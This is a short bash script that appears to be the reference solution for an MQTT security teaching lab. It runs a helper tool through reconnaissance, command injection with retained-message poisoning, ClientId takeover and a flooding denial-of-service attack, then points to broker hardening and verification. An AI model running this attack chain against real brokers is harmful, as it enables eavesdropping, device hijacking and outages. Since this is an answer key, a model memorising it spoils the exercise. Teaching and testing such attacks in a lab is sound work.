#!/bin/bash
# solve.sh -- reference solution: run the full A1->A4 attack chain, then the
# post-hardening verification. See the instructor guide. Run with: bash solve.sh
cd /home/ubuntu
echo "=== A1: reconnaissance / eavesdropping ==="
python3 mqtt_attack.py recon
echo "=== A2: command injection + retained poisoning ==="
python3 mqtt_attack.py inject
echo "=== A3: ClientId takeover ==="
python3 mqtt_attack.py takeover
echo "=== A4: flooding DoS ==="
python3 mqtt_attack.py flood 10
echo
echo "Recon loot:"; head -8 /var/labresult/recon_loot.txt
echo
echo "Now harden the broker (on the broker container: sudo bash lab/harden.sh),"
echo "then run:  python3 mqtt_attack.py verify"
